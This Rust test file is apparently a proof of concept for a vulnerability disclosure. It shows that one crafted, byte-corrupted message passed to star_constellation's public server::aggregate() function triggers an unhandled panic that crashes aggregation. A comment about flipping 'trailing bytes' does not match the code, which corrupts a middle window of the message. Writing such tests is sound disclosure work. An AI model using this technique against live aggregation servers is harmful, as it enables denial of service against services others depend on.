// External, public-API-only PoC: a single attacker submitting ONE
// crafted 2-layer message (threshold = 1, no other clients/colluders
// needed) to `star_constellation::api::server::aggregate()` can crash
// the aggregation process via an unhandled panic.
use star_constellation::api::{client, server};

#[test]
#[should_panic(expected = "called `Result::unwrap()` on an `Err` value")]
fn poc_public_api_aggregate_panics_on_corrupted_encrypted_layer() {
    let epoch = 0u8;
    let threshold = 1u32;
    // 2-layer nested measurement -> exactly one `encrypted_layers` entry.
    let measurement = vec![vec![1u8, 2, 3, 4], vec![5u8, 6, 7, 8]];

    let mut serialized = client::construct_message_with_local_sampling(
        &measurement,
        epoch,
        threshold,
        &[],
    )
    .expect("client message construction should succeed");

    // Flip the trailing bytes of the serialized message. Because
    // `encrypted_layers: Vec<Vec<u8>>` is the last field of
    // `SerializableNestedMessage`, its raw ciphertext bytes are the very
    // tail of the postcard-encoded buffer, so corrupting the tail bytes
    // directly corrupts the attacker-submitted `encrypted_layers[0]`
    // ciphertext content without disturbing any length prefixes before
    // it (a real attacker would simply construct the malicious ciphertext
    // bytes directly; this is just a convenient way to corrupt them from
    // outside the crate for this proof).
    let len = serialized.len();
    eprintln!("total serialized len = {}", len);
    // Flip a wide trailing window (not just the very last bytes) so we
    // are very likely to corrupt the length-prefix of some inner field
    // of the encrypted SerializableMessage, not just unstructured
    // trailing payload bytes.
    let start = len * 60 / 100;
    let end = len * 75 / 100;
    for b in serialized[start..end].iter_mut() {
        *b ^= 0xFF;
    }

    // A single attacker submits exactly one copy of their own crafted
    // message (threshold = 1), so no other clients are required.
    let snms_serialized = vec![serialized];

    // Calling the fully public aggregation entry point with num_layers = 2
    // (matching the 2-layer measurement) panics instead of returning a
    // recoverable error/AggregationResult.
    let res = server::aggregate(&snms_serialized, threshold, epoch, 2);
    eprintln!("serde_errors={} recovery_errors={} outputs={}", res.num_serde_errors(), res.num_recovery_errors(), res.outputs().len());
}
